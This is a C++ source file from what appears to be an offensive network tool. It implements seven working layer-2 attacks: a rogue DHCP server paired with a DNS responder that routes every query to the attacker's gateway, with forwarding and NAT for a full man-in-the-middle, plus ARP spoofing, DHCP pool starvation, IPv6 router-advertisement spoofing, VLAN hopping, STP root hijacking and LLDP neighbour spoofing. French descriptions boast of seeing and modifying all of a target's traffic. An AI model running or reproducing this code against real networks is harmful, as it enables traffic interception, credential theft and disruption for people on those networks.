/*
 * SPDX-License-Identifier: MIT
 */

#include "l2_attacks.h"

#include "frames.h"
#include "logger.h"
#include "raw_socket.h"

#include <arpa/inet.h>
#include <poll.h>
#include <sys/socket.h>

#include <chrono>
#include <cstdlib>
#include <cstring>
#include <random>
#include <string>
#include <thread>
#include <unordered_map>
#include <vector>

namespace badeth {
namespace {

AttackInfo make_info(const char* id,
                     const char* name,
                     const char* description,
                     const char* impact,
                     const char* detail,
                     const char* cve,
                     AttackCategory category,
                     const char* requires,
                     bool default_attack) {
    AttackInfo info;
    info.id = id;
    info.name = name;
    info.description = description;
    info.impact = impact;
    info.detail = detail;
    info.cve = cve;
    info.category = category;
    info.requires = requires;
    info.default_attack = default_attack;
    return info;
}

uint32_t ipv4(const char* text) {
    return inet_addr(text); // already network order for our uses
}

std::mt19937& rng() {
    static std::mt19937 engine{std::random_device{}()};
    return engine;
}

uint32_t random_u32() {
    return rng()();
}

// Reads a uint16 in network order from a buffer.
uint16_t be16(const uint8_t* p) {
    return static_cast<uint16_t>((p[0] << 8) | p[1]);
}

// ---------------------------------------------------------------------------
// Rogue DHCP + DNS: we become the default gateway and resolver.
// ---------------------------------------------------------------------------

constexpr const char* kRogueGateway = "10.42.0.1";
constexpr uint32_t kRogueNetmask = 0xFFFFFF00; // 255.255.255.0
constexpr uint32_t kPoolBase = 0x0A2A0064;     // 10.42.0.100
constexpr uint32_t kPoolSize = 51;
constexpr uint32_t kLeaseSeconds = 3600;

class RogueDhcpAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            context.log("cannot read interface MAC");
            return;
        }

        run_ip_command("ip addr replace " + std::string(kRogueGateway) +
                       "/24 dev " + context.interface_name());
        // Forward and NAT the target's traffic so this is a real MITM and not
        // a blackhole (works when an uplink exists, i.e. switch mode).
        run_ip_command("sysctl -w net.ipv4.ip_forward=1");
        run_ip_command("iptables -t nat -A POSTROUTING -o " + context.interface_name() +
                       " -j MASQUERADE");
        context.log(std::string("rogue dhcp up: gw/dns ") + kRogueGateway + " mac " +
                    mac_to_string(our_mac) + " (forwarding+nat)");

        std::thread dns_thread([this, &context, our_mac]() { dns_loop(context, our_mac); });

        try {
            RawSocket socket(context.interface_name(), ETH_P_ALL);
            std::vector<uint8_t> buffer(2048);
            std::unordered_map<std::string, uint32_t> leases;
            uint32_t next_pool = kPoolBase;

            while (!context.cancelled()) {
                const int length = socket.receive(buffer.data(), buffer.size(), 200);
                if (length <= 0) {
                    continue;
                }
                frames::DhcpMessage message;
                if (!parse_dhcp_frame(buffer.data(), static_cast<size_t>(length), message)) {
                    continue;
                }
                const int message_type = dhcp_message_type(message.options);
                const std::string client(mac_to_string(message.client_mac));

                if (message_type == 1) { // DHCPDISCOVER -> OFFER
                    const uint32_t offer_ip = take_pool_ip(next_pool, leases, message.client_mac);
                    send_dhcp_reply(socket, buffer.data(), message, our_mac, 2 /*OFFER*/, offer_ip,
                                    leases.count(client) > 0);
                    leases[client] = offer_ip;
                    context.log("OFFER " + ip_to_string(offer_ip) + " -> " + client);
                }
                else if (message_type == 3) { // DHCPREQUEST -> ACK or NAK
                    const auto lease = leases.find(client);
                    const bool in_pool = message.requested_ip >= kPoolBase &&
                                         message.requested_ip < kPoolBase + kPoolSize * 4;
                    if (lease != leases.end() || in_pool) {
                        const uint32_t ack_ip = lease != leases.end() ? lease->second : message.requested_ip;
                        send_dhcp_reply(socket, buffer.data(), message, our_mac, 5 /*ACK*/, ack_ip, false);
                        leases[client] = ack_ip;
                        context.log("ACK " + ip_to_string(ack_ip) + " -> " + client);
                    }
                    else {
                        send_dhcp_reply(socket, buffer.data(), message, our_mac, 6 /*NAK*/, 0, false);
                        context.log("NAK -> " + client);
                    }
                }
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }

        dns_thread.join();
        context.log("rogue dhcp down");
    }

private:
    static bool parse_dhcp_frame(const uint8_t* frame, size_t length, frames::DhcpMessage& out) {
        if (length < 14 + 20 + 8 + 240) {
            return false;
        }
        if (be16(frame + 12) != ETH_P_IP) {
            return false;
        }
        const uint8_t* ip = frame + 14 + 14; // ethernet + possible padding skipped below
        (void)ip;
        // Ethernet(14) + IPv4(>=20) + UDP(8).
        const uint8_t* ipv4_header = frame + 14;
        const size_t ip_header_length = static_cast<size_t>((ipv4_header[0] & 0x0F) * 4);
        if (ipv4_header[9] != 17) { // UDP
            return false;
        }
        const uint8_t* udp = frame + 14 + ip_header_length;
        if (be16(udp + 2) != 67 && be16(udp + 4) != 67) { // bootps
            return false;
        }
        return frames::parse_dhcp(frame + 14 + ip_header_length + 8,
                                  length - 14 - ip_header_length - 8,
                                  out);
    }

    static int dhcp_message_type(const std::vector<uint8_t>& options) {
        for (size_t i = 0; i + 2 < options.size(); ++i) {
            if (options[i] == 53) {
                return options[i + 2];
            }
        }
        return 0;
    }

    static uint32_t take_pool_ip(uint32_t& next_pool,
                                 const std::unordered_map<std::string, uint32_t>& leases,
                                 const uint8_t* client_mac) {
        (void)client_mac;
        for (uint32_t attempt = 0; attempt < kPoolSize; ++attempt) {
            const uint32_t candidate = kPoolBase + (next_pool % kPoolSize) * 4;
            next_pool += 4;
            bool taken = false;
            for (const auto& lease : leases) {
                if (lease.second == candidate) {
                    taken = true;
                    break;
                }
            }
            if (!taken) {
                return candidate;
            }
        }
        return kPoolBase;
    }

    static std::string ip_to_string(uint32_t ip_network_order) {
        char buffer[INET_ADDRSTRLEN] = {0};
        inet_ntop(AF_INET, &ip_network_order, buffer, sizeof(buffer));
        return buffer;
    }

    void send_dhcp_reply(RawSocket& socket,
                         const uint8_t* request_frame,
                         const frames::DhcpMessage& request,
                         const uint8_t our_mac[6],
                         uint8_t type,
                         uint32_t ip,
                         bool renew) {
        std::vector<uint8_t> options;
        options.push_back(53);
        options.push_back(1);
        options.push_back(type);
        options.insert(options.end(), {1, 4, 255, 255, 255, 0});                      // subnet mask
        const uint32_t gateway = ipv4(kRogueGateway);
        options.insert(options.end(), {3, 4});
        options.insert(options.end(), reinterpret_cast<const uint8_t*>(&gateway),
                       reinterpret_cast<const uint8_t*>(&gateway) + 4);               // router
        options.insert(options.end(), {6, 4});
        options.insert(options.end(), reinterpret_cast<const uint8_t*>(&gateway),
                       reinterpret_cast<const uint8_t*>(&gateway) + 4);               // dns
        const uint32_t lease = htonl(kLeaseSeconds);
        options.insert(options.end(), {51, 4});
        options.insert(options.end(), reinterpret_cast<const uint8_t*>(&lease),
                       reinterpret_cast<const uint8_t*>(&lease) + 4);                 // lease time
        options.insert(options.end(), {54, 4});
        options.insert(options.end(), reinterpret_cast<const uint8_t*>(&gateway),
                       reinterpret_cast<const uint8_t*>(&gateway) + 4);               // server id
        options.push_back(255);

        frames::DhcpMessage reply;
        reply.operation = 2;
        reply.transaction_id = request.transaction_id;
        std::memcpy(reply.client_mac, request.client_mac, 6);
        reply.offered_ip = ip;
        reply.options = std::move(options);

        std::vector<uint8_t> packet = frames::build_dhcp(reply);
        // Ethernet(14) + IPv4(20) + UDP(8) + BOOTP/DHCP payload.
        std::vector<uint8_t> frame(14 + 20 + 8 + packet.size());
        const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        build_ethernet_header(frame.data(), broadcast, our_mac, ETH_P_IP);
        // IPv4 + UDP headers.
        uint8_t* ipv4_header = frame.data() + 14;
        ipv4_header[0] = 0x45;
        ipv4_header[1] = 0;
        const uint16_t ip_total = static_cast<uint16_t>(20 + 8 + packet.size());
        ipv4_header[2] = static_cast<uint8_t>(ip_total >> 8);
        ipv4_header[3] = static_cast<uint8_t>(ip_total & 0xFF);
        ipv4_header[8] = 64;  // ttl
        ipv4_header[9] = 17;  // udp
        const uint32_t source_ip = ipv4(kRogueGateway);
        std::memcpy(ipv4_header + 12, &source_ip, 4);
        std::memcpy(ipv4_header + 16, broadcast, 4);
        const uint16_t checksum = internet_checksum(ipv4_header, 20);
        ipv4_header[10] = static_cast<uint8_t>(checksum >> 8);
        ipv4_header[11] = static_cast<uint8_t>(checksum & 0xFF);

        uint8_t* udp_header = ipv4_header + 20;
        udp_header[0] = 0; udp_header[1] = 67;   // source port bootps
        udp_header[2] = 0; udp_header[3] = 68;   // destination port bootpc
        const uint16_t udp_length = static_cast<uint16_t>(8 + packet.size());
        udp_header[4] = static_cast<uint8_t>(udp_length >> 8);
        udp_header[5] = static_cast<uint8_t>(udp_length & 0xFF);
        std::memcpy(udp_header + 8, packet.data(), packet.size());

        socket.send(frame.data(), frame.size());
        (void)request_frame;
        (void)renew;
    }

    void dns_loop(AttackContext& context, const uint8_t our_mac[6]) {
        const int fd = ::socket(AF_INET, SOCK_DGRAM, 0);
        if (fd < 0) {
            return;
        }
        sockaddr_in address{};
        address.sin_family = AF_INET;
        address.sin_port = htons(53);
        address.sin_addr.s_addr = ipv4(kRogueGateway);
        if (::bind(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) < 0) {
            ::close(fd);
            return;
        }

        std::vector<uint8_t> buffer(512);
        while (!context.cancelled()) {
            pollfd descriptor{fd, POLLIN, 0};
            const int ready = ::poll(&descriptor, 1, 200);
            if (ready <= 0) {
                continue;
            }
            sockaddr_in sender{};
            socklen_t sender_length = sizeof(sender);
            const ssize_t length = ::recvfrom(fd, buffer.data(), buffer.size(), 0,
                                              reinterpret_cast<sockaddr*>(&sender),
                                              &sender_length);
            if (length < 16) {
                continue;
            }
            // Answer every A/AAAA query with our gateway address.
            size_t cursor = 12;
            while (cursor < static_cast<size_t>(length) && buffer[cursor] != 0) {
                cursor += 1 + buffer[cursor];
            }
            cursor += 5; // null + qtype + qclass
            std::vector<uint8_t> response(buffer.begin(), buffer.begin() + cursor);
            response[2] = static_cast<uint8_t>(response[2] | 0x80); // response flag
            response[3] = 0x80;                                     // recursion available
            response[6] = 0; response[7] = 1;                       // ancount 1
            const uint32_t answer_ip = ipv4(kRogueGateway);
            response.insert(response.end(), {0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01,
                                             0x00, 0x00, 0x00, 0x3C, 0x00, 0x04});
            response.insert(response.end(),
                            reinterpret_cast<const uint8_t*>(&answer_ip),
                            reinterpret_cast<const uint8_t*>(&answer_ip) + 4);

            ::sendto(fd, response.data(), response.size(), 0,
                     reinterpret_cast<sockaddr*>(&sender), sender_length);

            context.log("dns answer -> gateway");
            (void)our_mac;
        }
        ::close(fd);
    }
};

// ---------------------------------------------------------------------------
// ARP impersonation: answer every ARP request claiming the queried IP.
// ---------------------------------------------------------------------------

std::string ip_to_string(uint32_t ip_network_order) {
    char buffer[INET_ADDRSTRLEN] = {0};
    inet_ntop(AF_INET, &ip_network_order, buffer, sizeof(buffer));
    return buffer;
}

class ArpSpoofAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            context.log("cannot read interface MAC");
            return;
        }
        try {
            RawSocket socket(context.interface_name(), ETH_P_ARP);
            std::vector<uint8_t> buffer(2048);
            std::unordered_map<uint32_t, int> impersonated;
            while (!context.cancelled()) {
                const int length = socket.receive(buffer.data(), buffer.size(), 200);
                if (length < 42) {
                    continue;
                }
                if (be16(buffer.data() + 12) != ETH_P_ARP) {
                    continue;
                }
                frames::ArpPacket packet;
                if (!frames::parse_arp(buffer.data() + 14, static_cast<size_t>(length) - 14, packet)) {
                    continue;
                }
                if (packet.operation != 1) {
                    continue;
                }
                // Impersonate whatever IP the requester is looking for.
                std::vector<uint8_t> reply(42);
                frames::build_arp(reply.data(),
                                  2,
                                  our_mac,
                                  packet.target_ip,
                                  packet.sender_mac,
                                  packet.sender_ip);
                socket.send(reply.data(), reply.size());
                impersonated[packet.target_ip]++;
                context.log("arp spoof: claim " + ip_to_string(packet.target_ip) + " for " +
                            mac_to_string(packet.sender_mac));
            }
            context.log("arp spoof: " + std::to_string(impersonated.size()) + " ips impersonated");
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }
};

// ---------------------------------------------------------------------------
// DHCP starvation: exhaust the server pool, then serve stragglers ourselves.
// ---------------------------------------------------------------------------

class DhcpStarveAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            return;
        }
        try {
            RawSocket socket(context.interface_name(), ETH_P_ALL);
            std::vector<uint8_t> buffer(2048);
            int leased = 0;
            int silent = 0;
            const auto start = std::chrono::steady_clock::now();

            while (!context.cancelled()) {
                if (std::chrono::duration_cast<std::chrono::seconds>(
                        std::chrono::steady_clock::now() - start) > std::chrono::seconds(300)) {
                    context.log("starve window finished (300 s)");
                    break;
                }

                // Random client identity for this cycle.
                uint8_t client_mac[6];
                client_mac[0] = 0x02;
                for (int i = 1; i < 6; ++i) {
                    client_mac[i] = static_cast<uint8_t>(random_u32() & 0xFF);
                }
                frames::DhcpMessage discover;
                discover.operation = 1;
                discover.transaction_id = random_u32();
                std::memcpy(discover.client_mac, client_mac, 6);
                discover.options = {53, 1, 1, 255}; // DHCPDISCOVER

                send_broadcast_dhcp(socket, our_mac, discover);

                // Wait briefly for an OFFER, then REQUEST it to consume a lease.
                bool offered = false;
                for (int attempt = 0; attempt < 5 && !offered && !context.cancelled(); ++attempt) {
                    const int length = socket.receive(buffer.data(), buffer.size(), 100);
                    if (length <= 0) {
                        continue;
                    }
                    frames::DhcpMessage message;
                    if (!parse_dhcp_reply(buffer.data(), static_cast<size_t>(length), message)) {
                        continue;
                    }
                    if (dhcp_type(message.options) == 2 && message.offered_ip != 0) {
                        offered = true;
                        frames::DhcpMessage request;
                        request.operation = 1;
                        request.transaction_id = random_u32();
                        std::memcpy(request.client_mac, client_mac, 6);
                        request.options = {53, 1, 3, 50, 4};
                        request.options.insert(request.options.end(),
                                               reinterpret_cast<const uint8_t*>(&message.offered_ip),
                                               reinterpret_cast<const uint8_t*>(&message.offered_ip) + 4);
                        request.options.push_back(54);
                        request.options.insert(request.options.end(),
                                               reinterpret_cast<const uint8_t*>(&message.offered_ip),
                                               reinterpret_cast<const uint8_t*>(&message.offered_ip) + 4);
                        request.options.push_back(255);
                        send_broadcast_dhcp(socket, our_mac, request);
                        leased++;
                        if (leased % 10 == 0) {
                            context.log("starve: " + std::to_string(leased) + " leases consumed");
                        }
                    }
                }
                if (!offered) {
                    silent++;
                    if (silent % 20 == 1) {
                        context.log("starve: no offer (" + std::to_string(silent) +
                                    " silent cycles, pool likely exhausted)");
                    }
                }
            }
            context.log("starve done: " + std::to_string(leased) + " leases consumed");
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }

private:
    static int dhcp_type(const std::vector<uint8_t>& options) {
        for (size_t i = 0; i + 2 < options.size(); ++i) {
            if (options[i] == 53) {
                return options[i + 2];
            }
        }
        return 0;
    }

    static bool parse_dhcp_reply(const uint8_t* frame, size_t length, frames::DhcpMessage& out) {
        if (length < 14 + 20 + 8 + 240 || be16(frame + 12) != ETH_P_IP) {
            return false;
        }
        const uint8_t* ipv4_header = frame + 14;
        const size_t ip_header_length = static_cast<size_t>((ipv4_header[0] & 0x0F) * 4);
        if (ipv4_header[9] != 17) {
            return false;
        }
        return frames::parse_dhcp(frame + 14 + ip_header_length + 8,
                                  length - 14 - ip_header_length - 8,
                                  out);
    }

    static void send_broadcast_dhcp(RawSocket& socket,
                                    const uint8_t our_mac[6],
                                    const frames::DhcpMessage& message) {
        std::vector<uint8_t> packet = frames::build_dhcp(message);
        // Ethernet(14) + IPv4(20) + UDP(8) + BOOTP/DHCP payload.
        std::vector<uint8_t> frame(14 + 20 + 8 + packet.size());
        const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        build_ethernet_header(frame.data(), broadcast, our_mac, ETH_P_IP);
        uint8_t* ipv4_header = frame.data() + 14;
        ipv4_header[0] = 0x45;
        const uint16_t ip_total = static_cast<uint16_t>(20 + 8 + packet.size());
        ipv4_header[2] = static_cast<uint8_t>(ip_total >> 8);
        ipv4_header[3] = static_cast<uint8_t>(ip_total & 0xFF);
        ipv4_header[8] = 64;
        ipv4_header[9] = 17;
        const uint32_t source_ip = ipv4("0.0.0.0");
        const uint32_t destination_ip = ipv4("255.255.255.255");
        std::memcpy(ipv4_header + 12, &source_ip, 4);
        std::memcpy(ipv4_header + 16, &destination_ip, 4);
        const uint16_t checksum = internet_checksum(ipv4_header, 20);
        ipv4_header[10] = static_cast<uint8_t>(checksum >> 8);
        ipv4_header[11] = static_cast<uint8_t>(checksum & 0xFF);
        uint8_t* udp_header = ipv4_header + 20;
        udp_header[0] = 0x44; udp_header[1] = 0x43; // client 68 -> server 67
        const uint16_t udp_length = static_cast<uint16_t>(8 + packet.size());
        udp_header[4] = static_cast<uint8_t>(udp_length >> 8);
        udp_header[5] = static_cast<uint8_t>(udp_length & 0xFF);
        std::memcpy(udp_header + 8, packet.data(), packet.size());
        socket.send(frame.data(), frame.size());
    }
};

// ---------------------------------------------------------------------------
// IPv6 RA spoof: win the default-route election with a high preference.
// ---------------------------------------------------------------------------

class Ipv6RaAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            return;
        }
        run_ip_command("ip link set " + context.interface_name() + " up");

        frames::RouterAdvertisement advertisement;
        std::memcpy(advertisement.source_mac, our_mac, 6);
        advertisement.prefix[0] = 0xFD;
        advertisement.prefix[1] = static_cast<uint8_t>(random_u32() & 0xFF);
        advertisement.preference = 0x01;
        advertisement.dns[0] = 0xFD;
        advertisement.dns[1] = advertisement.prefix[1];
        advertisement.dns[15] = 1;

        std::vector<uint8_t> packet(128);
        const size_t packet_length = frames::build_router_advertisement(packet.data(), advertisement);

        try {
            RawSocket socket(context.interface_name(), ETH_P_IPV6);
            std::vector<uint8_t> frame(14 + packet_length);
            const uint8_t destination[6] = {0x33, 0x33, 0x00, 0x00, 0x00, 0x01}; // ff02::1
            build_ethernet_header(frame.data(), destination, our_mac, ETH_P_IPV6);
            std::memcpy(frame.data() + 14, packet.data(), packet_length);

            context.log("ipv6 ra: prefix fd" +
                        to_hex(advertisement.prefix[1]) + "::/64 dns fd" + to_hex(advertisement.prefix[1]) + "::1");
            while (!context.cancelled()) {
                socket.send(frame.data(), frame.size());
                if (!context.sleep_ms(3000)) {
                    break;
                }
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }

private:
    static std::string to_hex(uint8_t value) {
        char buffer[3];
        std::snprintf(buffer, sizeof(buffer), "%02x", value);
        return buffer;
    }
};

// ---------------------------------------------------------------------------
// VLAN hopping: double-tagged frames escape to the native VLAN.
// ---------------------------------------------------------------------------

class VlanHopAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            return;
        }
        try {
            RawSocket socket(context.interface_name(), ETH_P_ALL);
            // ARP probe payload (28 bytes): who-has 169.254.0.1.
            uint8_t arp_probe[28];
            const uint8_t zeros[6] = {0, 0, 0, 0, 0, 0};
            uint8_t arp_frame[42];
            frames::build_arp(arp_frame, 1, our_mac, ipv4("169.254.0.2"), zeros,
                              ipv4("169.254.0.1"));
            std::memcpy(arp_probe, arp_frame + 14, 28);

            uint8_t frame[64];
            const size_t frame_length = frames::build_double_tagged(
                frame, zeros, our_mac, 1, 2, arp_probe, 28);

            context.log("vlan hop: sweeping inner vlans 2..4094 (outer=1)");
            while (!context.cancelled()) {
                for (uint16_t vlan = 2; vlan <= 4094 && !context.cancelled(); ++vlan) {
                    frames::build_double_tagged(frame, zeros, our_mac, 1, vlan, arp_probe, 28);
                    socket.send(frame, frame_length);
                    if (vlan % 256 == 0) {
                        context.sleep_ms(5);
                    }
                }
                context.log("vlan hop: sweep complete, repeating");
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }
};

// ---------------------------------------------------------------------------
// STP root hijack: claim root with priority 0 forever.
// ---------------------------------------------------------------------------

class StpRootAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            return;
        }
        std::vector<uint8_t> frame(64);
        const size_t length = frames::build_bpdu(frame.data(), our_mac, 0);
        try {
            RawSocket socket(context.interface_name(), ETH_P_ALL);
            int sent = 0;
            while (!context.cancelled()) {
                socket.send(frame.data(), length);
                sent++;
                if (sent % 10 == 1) {
                    context.log("stp: root claim sent #" + std::to_string(sent));
                }
                if (!context.sleep_ms(2000)) {
                    break;
                }
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }
};

// ---------------------------------------------------------------------------
// LLDP ghost: appear as a phantom neighbor on every switch in reach.
// ---------------------------------------------------------------------------

class LldpGhostAttack : public Attack {
public:
    const AttackInfo& info() const override;

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            return;
        }
        frames::LldpAdvertisement advertisement;
        std::memcpy(advertisement.chassis_mac, our_mac, 6);
        advertisement.ttl_seconds = 120;
        std::vector<uint8_t> frame(128);
        const size_t length = frames::build_lldp(frame.data(), advertisement);
        try {
            RawSocket socket(context.interface_name(), ETH_P_ALL);
            int sent = 0;
            while (!context.cancelled()) {
                socket.send(frame.data(), length);
                sent++;
                context.log("lldp: ghost neighbor advertised #" + std::to_string(sent));
                if (!context.sleep_ms(30000)) {
                    break;
                }
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }
};
const AttackInfo& rogue_dhcp_info() {
    static const AttackInfo info = make_info(
        "rogue-dhcp", "Rogue DHCP + DNS",
        "On devient la passerelle et le DNS de la cible.",
        "Tout le trafic Internet de la cible traverse notre carte: on peut tout voir et tout modifier (MITM complet).",
        "Quand la cible demande une adresse IP, on repond en lui donnant NOTRE passerelle et NOTRE DNS. "
        "Elle navigue donc via nous sans s'en apercevoir. En mode switch, nous forwardons et "
        "NATons son trafic (vrai MITM); en branchement direct sans uplink, son Internet "
        "passe par nous mais ne sort pas (blackhole). Attaque par defaut: marche sur "
        "n'importe quel port switch non protege.",
        "", AttackCategory::Infra,
        "port switch non protege ou cable direct; la cible doit prendre un bail DHCP", true);
    return info;
}

const AttackInfo& arp_spoof_info() {
    static const AttackInfo info = make_info(
        "arp-spoof", "Usurpateur ARP",
        "On se fait passer pour n'importe quelle IP du reseau.",
        "La cible nous envoie son trafic en croyant parler a la vraie machine (gateway, serveur, impressions...).",
        "Sur ce reseau, on repond a CHAQUE requete ARP en claiming l'IP interrogee. Les tables ARP des "
        "cibles se mettent a jour toutes seules: on devient le point de passage de tout le segment.",
        "", AttackCategory::Infra,
        "cibles IPv4 qui acceptent les reponses ARP non sollicitees", false);
    return info;
}

const AttackInfo& dhcp_starve_info() {
    static const AttackInfo info = make_info(
        "dhcp-starve", "Faim DHCP",
        "On epuise le pool DHCP du serveur.",
        "Quand la cible demande une IP, le serveur n'a plus rien a donner: c'est nous qui servons (et donc qui controlons).",
        "On inonde le serveur DHCP de fausses demandes avec des adresses MAC aleatoires jusqu'a vider le "
        "pool. Les nouveaux clients (dont la cible) doivent alors passer par nous.",
        "", AttackCategory::Infra,
        "serveur DHCP avec pool limite", false);
    return info;
}

const AttackInfo& ipv6_ra_info() {
    static const AttackInfo info = make_info(
        "ipv6-ra", "Voleur de route IPv6",
        "On vole silencieusement la route par defaut et le DNS IPv6.",
        "Le trafic IPv6 de la cible passe par nous: meme sans switch protege, c'est souvent invisible.",
        "On diffuse des annonces IPv6 (RA) avec une priorite maximale et notre serveur DNS (RDNSS). "
        "Les cibles IPv6 nous choisissent comme passerelle par defaut sans alerte.",
        "", AttackCategory::Infra,
        "IPv6 active sur le segment", false);
    return info;
}

const AttackInfo& vlan_hop_info() {
    static const AttackInfo info = make_info(
        "vlan-hop", "Escapade VLAN",
        "On atteint les autres VLAN du switch sans y etre autorise.",
        "Depuis le VLAN natif, on atteignent les VLAN isoles de l'entreprise: le cloisonnement saute.",
        "On envoie des trames avec DOUBLE etiquette 802.1Q: le switch lit la premiere, depose la deuxieme, "
        "et la trame arrive dans le VLAN cible. On sonde toute la plage de VLAN.",
        "", AttackCategory::Infra,
        "switch autorisant le double tagging", false);
    return info;
}

const AttackInfo& stp_root_info() {
    static const AttackInfo info = make_info(
        "stp-root", "Roi du reseau (STP)",
        "On devient la racine de l'arbre du switch.",
        "Tout le trafic reseau est recalcule pour passer par nous: on controlle les chemins.",
        "On envoie des BPDUs avec une priorite de 0 (superieure a tout switch). Le spanning-tree nous "
        "elisent racine et recalcule tous les chemins autour de notre carte.",
        "", AttackCategory::Infra,
        "reseau avec STP actif", false);
    return info;
}

const AttackInfo& lldp_ghost_info() {
    static const AttackInfo info = make_info(
        "lldp-ghost", "Voisin fantome",
        "On apparait comme voisin officiel des switchs.",
        "Les inventaires reseau (LLDP/CDP) montrent notre carte comme un switch voisin: plus rien n'est secret.",
        "On diffuse des annonces LLDP toutes les 30 s avec notre identite. Chaque switch qui nous entend "
        "nous reference comme voisin dans sa base d'inventaire.",
        "", AttackCategory::Infra,
        "switchs cibles avec LLDP active", false);
    return info;
}



const AttackInfo& RogueDhcpAttack::info() const { return rogue_dhcp_info(); }
const AttackInfo& ArpSpoofAttack::info() const { return arp_spoof_info(); }
const AttackInfo& DhcpStarveAttack::info() const { return dhcp_starve_info(); }
const AttackInfo& Ipv6RaAttack::info() const { return ipv6_ra_info(); }
const AttackInfo& VlanHopAttack::info() const { return vlan_hop_info(); }
const AttackInfo& StpRootAttack::info() const { return stp_root_info(); }
const AttackInfo& LldpGhostAttack::info() const { return lldp_ghost_info(); }

} // namespace

const std::vector<AttackEntry>& l2_attack_entries() {
    static const std::vector<AttackEntry> entries = {
        {rogue_dhcp_info(), &create_rogue_dhcp_attack},
        {arp_spoof_info(), &create_arp_spoof_attack},
        {dhcp_starve_info(), &create_dhcp_starve_attack},
        {ipv6_ra_info(), &create_ipv6_ra_attack},
        {vlan_hop_info(), &create_vlan_hop_attack},
        {stp_root_info(), &create_stp_root_attack},
        {lldp_ghost_info(), &create_lldp_ghost_attack},
    };
    return entries;
}

std::unique_ptr<Attack> create_rogue_dhcp_attack() { return std::make_unique<RogueDhcpAttack>(); }
std::unique_ptr<Attack> create_arp_spoof_attack() { return std::make_unique<ArpSpoofAttack>(); }
std::unique_ptr<Attack> create_dhcp_starve_attack() { return std::make_unique<DhcpStarveAttack>(); }
std::unique_ptr<Attack> create_ipv6_ra_attack() { return std::make_unique<Ipv6RaAttack>(); }
std::unique_ptr<Attack> create_vlan_hop_attack() { return std::make_unique<VlanHopAttack>(); }
std::unique_ptr<Attack> create_stp_root_attack() { return std::make_unique<StpRootAttack>(); }
std::unique_ptr<Attack> create_lldp_ghost_attack() { return std::make_unique<LldpGhostAttack>(); }

} // namespace badeth